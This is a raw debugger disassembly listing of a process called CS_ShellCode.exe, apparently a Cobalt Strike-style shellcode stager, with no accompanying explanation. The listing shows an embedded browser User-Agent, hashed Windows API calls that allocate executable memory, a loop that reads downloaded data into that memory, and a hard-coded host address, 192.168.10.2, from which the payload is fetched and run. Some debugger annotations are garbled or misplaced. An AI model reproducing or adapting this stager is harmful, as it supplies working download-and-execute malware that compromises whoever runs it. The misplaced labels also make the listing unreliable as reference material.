00D441DA                                         | 20AB D0E44278               | and byte ptr ds:[ebx+7842E4D0],ch               |
00D441E0                                         | AD                          | lodsd                                           |
00D441E1                                         | D13A                        | sar dword ptr ds:[edx],1                        |
00D441E3                                         | 9F                          | lahf                                            |
00D441E4                                         | 60                          | pushad                                          |
00D441E5                                         | 7D B7                       | jge cs_shellcode.D4419E                         |
00D441E7                                         | AC                          | lodsb                                           |
00D441E8                                         | 4B                          | dec ebx                                         |
00D441E9                                         | A2 00557365                 | mov byte ptr ds:[65735500],al                   |
00D441EE                                         | 72 2D                       | jb cs_shellcode.D4421D                          |
00D441F0                                         | 41                          | inc ecx                                         |
00D441F1                                         | 6765:6E                     | outsb                                           |
00D441F4                                         | 74 3A                       | je cs_shellcode.D44230                          |
00D441F6                                         | 204D 6F                     | and byte ptr ss:[ebp+6F],cl                     |
00D441F9                                         | 7A 69                       | jp cs_shellcode.D44264                          |
00D441FB                                         | 6C                          | insb                                            |
00D441FC                                         | 6C                          | insb                                            |
00D441FD                                         | 61                          | popad                                           |
00D441FE                                         | 2F                          | das                                             |
00D441FF                                         | 35 2E302028                 | xor eax,2820302E                                | eax:unsigned char *buf
00D44204                                         | 636F 6D                     | arpl word ptr ds:[edi+6D],bp                    |
00D44207                                         | 70 61                       | jo cs_shellcode.D4426A                          |
00D44209                                         | 74 69                       | je cs_shellcode.D44274                          |
00D4420B                                         | 626C65 3B                   | bound ebp,qword ptr ss:[ebp+3B]                 |
00D4420F                                         | 204D 53                     | and byte ptr ss:[ebp+53],cl                     |
00D44212                                         | 49                          | dec ecx                                         |
00D44213                                         | 45                          | inc ebp                                         |
00D44214                                         | 2039                        | and byte ptr ds:[ecx],bh                        |
00D44216                                         | 2E:303B                     | xor byte ptr cs:[ebx],bh                        |
00D44219                                         | 2057 69                     | and byte ptr ds:[edi+69],dl                     |
00D4421C                                         | 6E                          | outsb                                           |
00D4421D                                         | 64:6F                       | outsd                                           |
00D4421F                                         | 77 73                       | ja cs_shellcode.D44294                          |
00D44221                                         | 204E 54                     | and byte ptr ds:[esi+54],cl                     |
00D44224                                         | 2036                        | and byte ptr ds:[esi],dh                        | byte ptr ds:[esi]:&"C:\\Users\\At\\Desktop\\CS_ShellCode.exe"
00D44226                                         | 2E:313B                     | xor dword ptr cs:[ebx],edi                      | edi:&"ALLUSERSPROFILE=C:\\ProgramData"
00D44229                                         | 2057 4F                     | and byte ptr ds:[edi+4F],dl                     |
00D4422C                                         | 57                          | push edi                                        | edi:&"ALLUSERSPROFILE=C:\\ProgramData"
00D4422D                                         | 36:34 3B                    | xor al,3B                                       |
00D44230                                         | 205472 69                   | and byte ptr ds:[edx+esi*2+69],dl               |
00D44234                                         | 6465:6E                     | outsb                                           |
00D44237                                         | 74 2F                       | je cs_shellcode.D44268                          |
00D44239                                         | 35 2E303B20                 | xor eax,203B302E                                | eax:unsigned char *buf
00D4423E                                         | 4D                          | dec ebp                                         |
00D4423F                                         | 41                          | inc ecx                                         |
00D44240                                         | 54                          | push esp                                        |
00D44241                                         | 50                          | push eax                                        | eax:unsigned char *buf
00D44242                                         | 3B20                        | cmp esp,dword ptr ds:[eax]                      | dword ptr ds:[eax]:unsigned char *buf
00D44244                                         | 4D                          | dec ebp                                         |
00D44245                                         | 41                          | inc ecx                                         |
00D44246                                         | 54                          | push esp                                        |
00D44247                                         | 50                          | push eax                                        | eax:unsigned char *buf
00D44248                                         | 290D 0A00E4DD               | sub dword ptr ds:[DDE4000A],ecx                 |
00D4424E                                         | 30AF 8610A009               | xor byte ptr ds:[edi+9A01086],ch                |
00D44254                                         | 68 0F28C040                 | push 40C0280F                                   |
00D44259                                         | B9 F5659D39                 | mov ecx,399D65F5                                |
00D4425E                                         | 34 4D                       | xor al,4D                                       |
00D44260                                         | F672 09                     | div byte ptr ds:[edx+9]                         |
00D44263                                         | 805441 E8 0D                | adc byte ptr ds:[ecx+eax*2-18],D                |
00D44268                                         | 891408                      | mov dword ptr ds:[eax+ecx],edx                  | dword ptr ds:[eax+ecx*1]:unsigned char *buf
00D4426B                                         | 0E                          | push cs                                         |
00D4426C                                         | F9                          | stc                                             |
00D4426D                                         | 3F                          | aas                                             |
00D4426E                                         | 08A3 2ED95668               | or byte ptr ds:[ebx+6856D92E],ah                |
00D44274                                         | 1B8B 7A1FDAB3               | sbb ecx,dword ptr ds:[ebx-4C25E086]             |
00D4427A                                         | 65:016E 62                  | add dword ptr gs:[esi+62],ebp                   |
00D4427E                                         | 3A4C11 B8                   | cmp cl,byte ptr ds:[ecx+edx-48]                 |
00D44282                                         | EC                          | in al,dx                                        |
00D44283                                         | 116CEF 90                   | adc dword ptr ds:[edi+ebp*8-70],ebp             |
00D44287                                         | A4                          | movsb                                           |
00D44288                                         | 73 4A                       | jae cs_shellcode.D442D4                         |
00D4428A                                         | CA C395                     | ret far 95C3                                    |
00D4428D                                         | 88F0                        | mov al,dh                                       |
00D4428F                                         | 210E                        | and dword ptr ds:[esi],ecx                      | [dword ptr ds:[esi]]:"C:\\Users\\At\\Desktop\\CS_ShellCode.exe"
00D44291                                         | 9B                          | fwait                                           |
00D44292                                         | 5A                          | pop edx                                         |
00D44293                                         | 24 70                       | and al,70                                       |
00D44295                                         | 64:44                       | inc esp                                         |
00D44297                                         | 70 13                       | jo cs_shellcode.D442AC                          |
00D44299                                         | 01F0                        | add eax,esi                                     | eax:unsigned char *buf, esi:&"C:\\Users\\At\\Desktop\\CS_ShellCode.exe"
00D4429B                                         | BC B9E0A0CB                 | mov esp,CBA0E0B9                                |
00D442A0                                         | C2 C9F5                     | ret F5C9                                        |
00D442A3                                         | 7C BE                       | jl cs_shellcode.D44263                          |
00D442A5                                         | C8 9AFD CA                  | enter FD9A,CA                                   |
00D442A9                                         | 6A 89                       | push FFFFFF89                                   |
00D442AB                                         | 3C 6E                       | cmp al,6E                                       | 6E:'n'
00D442AD                                         | 01A0 21F352B1               | add dword ptr ds:[eax-4EAD0CDF],esp             |
00D442B3                                         | 43                          | inc ebx                                         |
00D442B4                                         | 60                          | pushad                                          |
00D442B5                                         | BA 2CC65531                 | mov edx,3155C62C                                |
00D442BA                                         | 72 0D                       | jb cs_shellcode.D442C9                          |
00D442BC                                         | D30D 0A984EAE               | ror dword ptr ds:[AE4E980A],cl                  |
00D442C2                                         | A6                          | cmpsb                                           |
00D442C3                                         | A3 523C03A7                 | mov dword ptr ds:[A7033C52],eax                 | eax:unsigned char *buf
00D442C8                                         | 36:CB                       | ret far                                         |
00D442CA                                         | 68 D0E0912B                 | push 2B91E0D0                                   |
00D442CF                                         | A5                          | movsd                                           |
00D442D0                                         | B3 52                       | mov bl,52                                       | 52:'R'
00D442D2                                         | 51                          | push ecx                                        |
00D442D3                                         | DB                          | ???                                             |
00D442D4                                         | A1 5CF54FC0                 | mov eax,dword ptr ds:[C04FF55C]                 | eax:unsigned char *buf
00D442D9                                         | FC                          | cld                                             |
00D442DA                                         | AD                          | lodsd                                           |
00D442DB                                         | 35 8091B579                 | xor eax,79B59180                                | eax:unsigned char *buf
00D442E0                                         | D4 0E                       | aam E                                           |
00D442E2                                         | CA 4A57                     | ret far 574A                                    |
00D442E5                                         | 6D                          | insd                                            |
00D442E6                                         | C6                          | ???                                             |
00D442E7                                         | B5 89                       | mov ch,89                                       |
00D442E9                                         | 36:8177 20 2FB83A10         | xor dword ptr ss:[edi+20],103AB82F              | [dword ptr ss:[edi+20]]:"CommonProgramW6432=C:\\Program Files\\Common Files"
00D442F1                                         | 48                          | dec eax                                         | eax:unsigned char *buf
00D442F2                                         | 41                          | inc ecx                                         |
00D442F3                                         | FB                          | sti                                             |
00D442F4                                         | 88C5                        | mov ch,al                                       |
00D442F6                                         | 17                          | pop ss                                          |
00D442F7                                         | C50D 5FB177C0               | lds ecx,fword ptr ds:[C077B15F]                 |
00D442FD                                         | 30C7                        | xor bh,al                                       |
00D442FF                                         | 6E                          | outsb                                           |
00D44300                                         | A1 4FA11683                 | mov eax,dword ptr ds:[8316A14F]                 | eax:unsigned char *buf
00D44305                                         | 5D                          | pop ebp                                         |
00D44306                                         | 36:7B F2                    | jnp cs_shellcode.D442FB                         |
00D44309                                         | 5A                          | pop edx                                         |
00D4430A                                         | F1                          | int1                                            |
00D4430B                                         | 21E0                        | and eax,esp                                     | eax:unsigned char *buf
00D4430D                                         | 882B                        | mov byte ptr ds:[ebx],ch                        |
00D4430F                                         | F4                          | hlt                                             |
00D44310                                         | 47                          | inc edi                                         | edi:&"ALLUSERSPROFILE=C:\\ProgramData"
00D44311                                         | FA                          | cli                                             |
00D44312                                         | 97                          | xchg edi,eax                                    | edi:&"ALLUSERSPROFILE=C:\\ProgramData", eax:unsigned char *buf
00D44313                                         | DB2E                        | fld tword ptr ds:[esi]                          | tbyte ptr ds:[esi]:&"C:\\Users\\At\\Desktop\\CS_ShellCode.exe"
00D44315                                         | F8                          | clc                                             |
00D44316                                         | 12F6                        | adc dh,dh                                       |
00D44318                                         | D5 85                       | aad 85                                          |
kernel32.ExitProcess
00D4431A                                         | 0068 F0                     | add byte ptr ds:[eax-10],ch                     | byte ptr ds:[eax-10]:___scrt_default_matherr
00D4431D                                         | B5 A2                       | mov ch,A2                                       |
00D4431F                                         | 56                          | push esi                                        | esi:&"C:\\Users\\At\\Desktop\\CS_ShellCode.exe"
00D44320                                         | FFD5                        | call ebp
kernel32.VitualAlloc                                     |
00D44322                                         | 6A 40                       | push 40                                         |
00D44324                                         | 68 00100000                 | push 1000                                       |
00D44329                                         | 68 00004000                 | push 400000                                     |
00D4432E                                         | 57                          | push edi                                        | edi:&"ALLUSERSPROFILE=C:\\ProgramData"
00D4432F                                         | 68 58A453E5                 | push E553A458                                   |
00D44334                                         | FFD5                        | call ebp                                        |
00D44336                                         | 93                          | xchg ebx,eax                                    | eax:unsigned char *buf
00D44337                                         | B9 00000000                 | mov ecx,0                                       |
00D4433C                                         | 01D9                        | add ecx,ebx                                     |
00D4433E                                         | 51                          | push ecx                                        |
00D4433F                                         | 53                          | push ebx                                        |
00D44340                                         | 89E7                        | mov edi,esp                                     |
00D44342                                         | 57                          | push edi                                        | edi:&"ALLUSERSPROFILE=C:\\ProgramData"
00D44343                                         | 68 00200000                 | push 2000                                       |
00D44348                                         | 53                          | push ebx                                        |
00D44349                                         | 56                          | push esi                                        | esi:&"C:\\Users\\At\\Desktop\\CS_ShellCode.exe"
00D4434A                                         | 68 129689E2                 | push E2899612                                   |
00D4434F                                         | FFD5                        | call ebp                                        |
00D44351                                         | 85C0                        | test eax,eax                                    | eax:unsigned char *buf
00D44353                                         | 74 C6                       | je cs_shellcode.D4431B                          |
00D44355                                         | 8B07                        | mov eax,dword ptr ds:[edi]                      | eax:unsigned char *buf, [dword ptr ds:[edi]]:"ALLUSERSPROFILE=C:\\ProgramData"
00D44357                                         | 01C3                        | add ebx,eax                                     | eax:unsigned char *buf
00D44359                                         | 85C0                        | test eax,eax                                    | eax:unsigned char *buf
00D4435B                                         | 75 E5                       | jne cs_shellcode.D44342                         |
00D4435D                                         | 58                          | pop eax                                         | eax:unsigned char *buf
00D4435E                                         | C3                          | ret                                             |
00D4435F                                         | E8 A9FDFFFF                 | call cs_shellcode.D4410D                        |
00D44364                                         | 3139                        | xor dword ptr ds:[ecx],edi                      | edi:&"ALLUSERSPROFILE=C:\\ProgramData"
00D44366                                         | 322E                        | xor ch,byte ptr ds:[esi]                        | byte ptr ds:[esi]:&"C:\\Users\\At\\Desktop\\CS_ShellCode.exe"
00D44368                                         | 3136                        | xor dword ptr ds:[esi],esi                      | [dword ptr ds:[esi]]:"C:\\Users\\At\\Desktop\\CS_ShellCode.exe", esi:&"C:\\Users\\At\\Desktop\\CS_ShellCode.exe"
00D4436A                                         | 382E                        | cmp byte ptr ds:[esi],ch                        | byte ptr ds:[esi]:&"C:\\Users\\At\\Desktop\\CS_ShellCode.exe"
00D4436C                                         | 3130                        | xor dword ptr ds:[eax],esi                      | dword ptr ds:[eax]:unsigned char *buf, esi:&"C:\\Users\\At\\Desktop\\CS_ShellCode.exe"
00D4436E                                         | 2E:3200                     | xor al,byte ptr cs:[eax]                        | byte ptr cs:[eax]:unsigned char *buf
00D44371                                         | 3ADE                        | cmp bl,dh                                       |
00D44373                                         | 68 B1000000                 | push B1                                         |
```
